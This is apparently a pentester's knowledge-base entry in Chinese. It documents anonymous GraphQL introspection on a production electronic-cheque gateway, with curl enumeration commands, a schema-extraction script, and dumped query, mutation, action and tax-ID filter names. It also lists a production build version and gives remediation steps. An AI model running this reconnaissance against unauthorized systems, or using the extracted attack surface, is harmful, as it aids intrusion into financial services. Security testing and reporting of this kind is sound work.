# 生产 GraphQL 子图匿名内省（/<module>/web/graphql）

> 结论一句话：模块化网关的内省开关是**逐子图独立**的。同一生产 host 上 `/e-checks/web/graphql` 匿名可导出完整 schema，`/companies/web/graphql` 却回 `code45`。必须一个子图一个子图地验，不能由一处推断全站。

## 0. 范围与合规
- 生产环境**只发只读内省**，不发 `mutation`、不做状态变更。
- 零凭据：不带 Cookie / Authorization / sessionToken。
- 请求间隔 ≥2s，避免触发风控。

## 1. 前置
- 目标为模块化 / 联邦 GraphQL 网关，路径形如 `/<module>/web/graphql`。
- 本机若挂系统代理或代理池，**必须** `curl --noproxy '*'`（requests 用 `trust_env=False`），否则代理错误页会造出假 200 —— 本类第一误报源。
- 有一个可信的业务前端 Origin（如 `https://<WEB_HOST>`），部分网关按 Origin 路由。

## 2. 一击判定某子图内省是否开启

```bash
curl -sS --noproxy '*' -D - -o intro.json \
  -H 'Content-Type: application/json' \
  -H 'Origin: https://<WEB_HOST>' \
  --data '{"query":"{ __schema{ queryType{name fields{name}} mutationType{name fields{name}} } }"}' \
  'https://<GQL_HOST>/e-checks/web/graphql'
```

**判据**

| 现象 | 结论 |
|---|---|
| HTTP 200，`data.__schema.queryType.fields` 为数组 | 内省开启，进入 §3 |
| HTTP 200/400，`extensions.error.__schema.code = 45`（"Tuvimos un error inesperado" / "Introspection is not allowed"） | **该子图**已关；换下一个模块路径，不要外推 |
| 403 / 405 / 404 | 路径或方法不对；GET 404 时改 POST 重试 |
| 200 但 body 是 HTML/代理页 | 代理未绕过，假阳性 |

本环境实测回显（生产）：

```
HTTP/1.1 200
{"data":{"__schema":{
  "queryType":{"name":"Query","fields":[
    {"name":"searchEChecks"},{"name":"toEndorseEChecksPage"},
    {"name":"personInformation"},{"name":"endorsementContacts"},
    {"name":"toAdvanceEChecks"},{"name":"advanceRateTiers"},
    {"name":"advanceEligibility"},{"name":"companyAdvanceLimits"},
    {"name":"advanceBatchEChecksPage"}]},
  "mutationType":{"name":"Mutation","fields":[
    {"name":"createSimulation"},{"name":"confirmSimulation"},
    {"name":"cancelSimulation"},{"name":"executeECheckAction"}]}}}}
```

响应里 `extensions.tracking` 会回 `service` 与 `server_version`（本例 `service=e-checks`、`server_version=gqlechecks-2026-11-05_1`），比 labs 的 `develop` 更能定位生产构建，写进报告。

## 3. 同 host 逐子图枚举（最容易漏的一步）

```bash
H=<GQL_HOST>
for m in companies e-checks payments cards transfers users; do
  printf '%-12s ' "$m"
  curl -sS --noproxy '*' -o /tmp/r.json -w '%{http_code} %{size_download}\n' \
    -H 'Content-Type: application/json' \
    --data '{"query":"{__schema{queryType{fields{name}}}}"}' \
    "https://$H/$m/web/graphql"
  head -c 120 /tmp/r.json; echo
done
```

实操细节：
- `GET` 返回 404/405 是**假阴性**，先改 `POST` 再判。
- `/web/graphql` 与 `/mobile/graphql` 是两套独立入口，都要试（本例 mobile 均 403）。
- 拿到根字段名后按业务词（`echeck` / `payment` / `advance` / `endorse` / `card`）反推还缺哪些模块。

同 host 对照实测：

| 子图路径 | 结果 |
|---|---|
| `/e-checks/web/graphql` | 200，内省全开（9 Query / 4 Mutation / 78 类型） |
| `/companies/web/graphql` | 200，`data.__schema=null` + `code45` |
| `/e-checks/mobile/graphql` | 403 |
| `/companies/mobile/graphql` | 403 |

## 4. 全量导出并抽取攻击面

用标准 IntrospectionQuery（`types{...FullType}` + `FullType` / `InputValue` / `TypeRef` 片段）POST 到该子图，落盘 `introspection.json`：

```bash
python3 - <<'EOF'
import json
s=json.load(open('introspection.json'))['data']['__schema']
print('types', len(s['types']))
for t in s['types']:
    if t['name'] in ('Query','Mutation'):
        print(t['name'], len(t['fields']), [f['name'] for f in t['fields']])
# 敏感输入对象字段
for t in s['types']:
    if t.get('inputFields'):
        print('IN', t['name'], [f['name'] for f in t['inputFields']])
EOF
```

本环境抽取到的契约规模与敏感面（作为打同名生产子图的字段级测试字典）：

- 类型总数 **78**
- `ECheckActionID`：18 个动作 —— `CUSTODY` / `RESCUE` / `REPUDIATE` / `CANCEL_ENDORSEMENT` / `ASK_DEVOLUTION` / `ACCEPT_DEVOLUTION` / `CANCEL_EMISSION` / `ENDORSE` / `ISSUE_CAC` / `VIEW_CAC` / `GENERATE_CERTIFICATE` / `CREATE_CESSION` / `ADMIT_CESSION` / `ADVANCE` 等
- `EChecksFilters`：`issuerTaxID` / `endorserTaxID` / `eCheckID` / `statuses` / `paymentDateFrom` / `paymentDateTo`
- `DocumentType`：`CUIT` / `CUIL` / `CDI`（阿根廷税号类）
- 其他：`PaginationCursorFilters`、`EChecksPageInput.movement`、`ListAdvanceEChecksFilters`
- 字段描述原文示例：`searchEChecks: Paginated list of cheques visible to the authenticated company, scoped by movement.`
- 指令：仅 `@companyWebAuth`（位于 `FIELD_DEFINITION`）

> `@companyWebAuth` 落在字段定义上只表示"该字段需要企业鉴权"，**不**表示匿名可调；不要据此误报"匿名可查业务数据"。

## 5. 阴性对照（决定定级，必做）

对每个根字段发一条最小合法查询：

```bash
curl -sS --noproxy '*' -H 'Content-Type: application/json' \
  --data '{"query":"{ toAdvanceEChecks { __typename } }"}' \
  'https://<GQL_HOST>/e-checks/web/graphql'
```

实测回显：

```json
{"errors":[{"message":"No tenés permiso para realizar esta acción",
 "path":["toAdvanceEChecks"],
 "extensions":{"error":{"toAdvanceEChecks":{"code":111}},
 "tracking":{"service":"e-checks","server_version":"gqlechecks-2026-11-05_1"}}}]}
```

判读：
- `code111` 全量覆盖 9 个 Query / 4 个 Mutation → 鉴权在 resolver 层生效，泄露**止于契约层**，按 `info-leak / medium` 记，报告明确写"未取得任何业务数据、未做状态变更"。
- 若某根字段返回真实数据 → 另立"未授权数据访问"条目，不要混进本条，严重度独立评估。

## 6. 为什么这条值得单独记

1. **反常识对照**：同一 host 上 `companies` 内省已关（code45），`e-checks` 却全开；只探一个子图会得出完全相反的结论。
2. **资金链路接口地图**：`executeECheckAction` + 18 个动作 + `EChecksFilters` 的税号/单号/日期过滤字段，构成电子支票预付、背书、转让、模拟确认全链路的定向测试字典。
3. **生产版本号外泄**：`gqlechecks-2026-11-05_1`，可用于比对已知漏洞。

## 7. 失败常见原因

- 未加 `--noproxy '*'` → 代理页假 200/假 404（最常见误判）。
- 只打主 `/graphql` 或只打一个子图，漏掉 `/<module>/web/graphql`。
- `GET` 404 就放弃（应改 `POST` 重试）。
- 直接套用 labs 的旧结论判定生产已关（本例恰好相反：labs 与生产 e-checks 都开，生产 companies 关）。
- WAF 按 Origin/Referer 拦 → 补正常 Origin，不要加攻击性指纹头。
- 把内省成功直接写成"数据泄露"，忽略 §5 阴性对照。

## 8. 处置建议

1. 对**每个子图**单独关闭 introspection（`validationRules` 去掉 `NoSchemaIntrospectionCustomRule` 之外的反向配置 / 直接禁用），不要只关网关主入口。
2. 生产与移动端入口分别核查（web 开了不代表 mobile 开，反之亦然）。
3. 统一各子图的错误出口与鉴权配置，避免"一个子图 code45、一个子图全开"的配置漂移。
4. 把 `server_version` 这类构建标识从 GraphQL 响应 tracking 中剥离。

## 9. 关联

- labs / 预发环境的多子图内省 + 前端 `window.SERVER_DATA` 泄露：见 kb 1147（本条是它在**生产侧**的补充与修正）。